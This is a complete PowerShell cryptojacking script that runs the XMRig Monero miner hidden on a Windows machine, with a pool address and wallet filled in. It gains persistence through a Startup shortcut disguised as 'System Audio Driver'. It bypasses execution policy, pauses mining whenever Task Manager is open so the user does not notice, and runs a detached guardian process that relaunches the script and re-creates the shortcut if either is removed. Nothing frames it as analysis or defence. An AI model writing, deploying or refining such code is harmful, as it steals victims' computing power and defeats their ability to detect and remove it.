# --- XMRIG CONFIGURATION - ENTER YOUR DETAILS HERE ---
$MiningPoolUrl = "pool.supportxmr.com:4444"  # REPLACE with your pool's address and port
$WalletAddress = "43WAM14ggx4UBcDpg1JezgCJg3vFra6H2KUZHfAycwMHRPyVJhWeuaVRkDJLv7M8x4jCcoPwxFU3KNQzJgRaS5fn2QMfucy" # REPLACE with your Monero wallet address
$WorkerName = $env:COMPUTERNAME               # Set automatically to this computer's name
# ----------------------------------------------------

# --- SCRIPT CONFIGURATION ---
$DebugMode = $true # Set to $false to hide console messages for silent operation
$MinerProcessName = "xmrig"
$MinerExecutable = "$PSScriptRoot\$MinerProcessName.exe"
$StartupFolderPath = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup"
$ShortcutPath = Join-Path $StartupFolderPath "SystemAudioDriver.lnk" # Disguised shortcut name
$CurrentScriptPath = $MyInvocation.MyCommand.Path

# --- FUNCTIONS ---

# Ensures the script runs on startup by creating a disguised shortcut.
function Ensure-StartupPersistence {
    if ($DebugMode) { Write-Host "[INFO] Checking startup persistence..." -ForegroundColor Gray }
    if (-not (Test-Path $ShortcutPath)) {
        if ($DebugMode) { Write-Host "[ACTION] Creating startup shortcut at $ShortcutPath" -ForegroundColor Yellow }
        $WshShell = New-Object -ComObject WScript.Shell
        $Shortcut = $WshShell.CreateShortcut($ShortcutPath)
        $Shortcut.TargetPath = "powershell.exe"
        $Shortcut.Arguments = "-WindowStyle Hidden -ExecutionPolicy Bypass -File `"$CurrentScriptPath`""
        $Shortcut.IconLocation = "wmploc.dll,100" # A generic system icon
        $Shortcut.Description = "System Audio Driver"
        $Shortcut.Save()
    }
}

# Determines the required mining intensity based on running processes.
function Get-MiningState {
    if ($DebugMode) { Write-Host "[INFO] Checking process states..." -ForegroundColor Gray }
    $isTaskMgrOpen = (Get-Process -Name "Taskmgr" -ErrorAction SilentlyContinue) -ne $null
    $isFlStudioOpen = (Get-Process -Name "FL Studio" -ErrorAction SilentlyContinue) -ne $null
    if ($DebugMode) { Write-Host "[DEBUG] Task Manager found: $isTaskMgrOpen" -ForegroundColor DarkGray }
    if ($DebugMode) { Write-Host "[DEBUG] FL Studio found: $isFlStudioOpen" -ForegroundColor DarkGray }

    if ($isTaskMgrOpen) {
        return "none" # Pause mining if Task Manager is open.
    } elseif ($isFlStudioOpen) {
        return "high" # High intensity (50% threads) if FL Studio is open.
    } else {
        return "low"  # Low intensity (25% threads) otherwise.
    }
}

# Manages the XMRig miner process.
function Manage-MinerProcess {
    param(
        [string]$TargetState
    )
    if ($DebugMode) { Write-Host "[INFO] Managing miner process for state: $TargetState" -ForegroundColor Gray }

    $existingMiner = Get-Process -Name $MinerProcessName -ErrorAction SilentlyContinue

    if ($TargetState -eq "none") {
        if ($existingMiner) {
            if ($DebugMode) { Write-Host "[ACTION] Target state is 'none'. Stopping XMRig..." -ForegroundColor Red }
            Stop-Process -Name $MinerProcessName -Force -ErrorAction SilentlyContinue
        }
        return
    }

    # Determine the command-line arguments for the target state.
    $threadHint = if ($TargetState -eq "high") { 50 } else { 25 }
    $arguments = "-o $MiningPoolUrl -u $WalletAddress -p $WorkerName -k --cpu-max-threads-hint=$threadHint --background --no-color"

    if ($existingMiner) {
        # Miner is running. Check if its command line matches the target state.
        $commandLine = (Get-CimInstance Win32_Process -Filter "ProcessId = $($existingMiner.Id)").CommandLine
        if ($commandLine -notlike "*--cpu-max-threads-hint=$threadHint*") {
            if ($DebugMode) { Write-Host "[ACTION] Config mismatch. Restarting XMRig with $threadHint% thread hint." -ForegroundColor Yellow }
            Stop-Process -Name $MinerProcessName -Force
            Start-Process -FilePath $MinerExecutable -ArgumentList $arguments -WindowStyle Hidden
        } else {
            if ($DebugMode) { Write-Host "[DEBUG] XMRig is already running with the correct configuration." -ForegroundColor DarkGray }
        }
    } else {
        if ($DebugMode) { Write-Host "[ACTION] XMRig process not found. Starting with $threadHint% thread hint." -ForegroundColor Green }
        Start-Process -FilePath $MinerExecutable -ArgumentList $arguments -WindowStyle Hidden
    }
}

# --- SELF-HEALING GUARDIAN ---
# This detached process restarts the main script if it's killed.
$GuardianScriptBlock = {
    param($MainScriptPath, $MainProcessId, $ShortcutPath)
    Wait-Process -Id $MainProcessId -ErrorAction SilentlyContinue
    while ((Get-Process -Name "Taskmgr", "explorer" -ErrorAction SilentlyContinue)) {
        Start-Sleep -Seconds 5
    }
    # Re-create shortcut if deleted and relaunch the main script.
    if (-not (Test-Path $ShortcutPath)) {
        $WshShell = New-Object -ComObject WScript.Shell
        $Shortcut = $WshShell.CreateShortcut($ShortcutPath)
        $Shortcut.TargetPath = "powershell.exe"; $Shortcut.Arguments = "-WindowStyle Hidden -ExecutionPolicy Bypass -File `"$MainScriptPath`""; $Shortcut.IconLocation = "wmploc.dll,100"; $Shortcut.Description = "System Audio Driver"; $Shortcut.Save()
    }
    Start-Process powershell.exe -ArgumentList "-WindowStyle Hidden -ExecutionPolicy Bypass -File `"$MainScriptPath`""
}

if ($env:GuardianStarted -ne "true") {
    $env:GuardianStarted = "true"
    Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -Command & { $GuardianScriptBlock }", "-MainScriptPath '$CurrentScriptPath'", "-MainProcessId $PID", "-ShortcutPath '$ShortcutPath'" -WindowStyle Hidden
}

# --- MAIN EXECUTION LOOP ---
if ($DebugMode) { Write-Host "--- Starting System Maintenance Script (Debug Mode) ---" }
Ensure-StartupPersistence
while ($true) {
    if ($DebugMode) { Write-Host "`n[INFO] Main loop running..." -ForegroundColor Cyan }
    try {
        $state = Get-MiningState
        if ($DebugMode) { Write-Host "[STATE] Determined mining state: $state" -ForegroundColor Magenta }
        Manage-MinerProcess -TargetState $state
    }
    catch {
        if ($DebugMode) { Write-Host "[ERROR] An error occurred in the main loop: $_" -ForegroundColor Red }
    }
    Start-Sleep -Seconds 2
}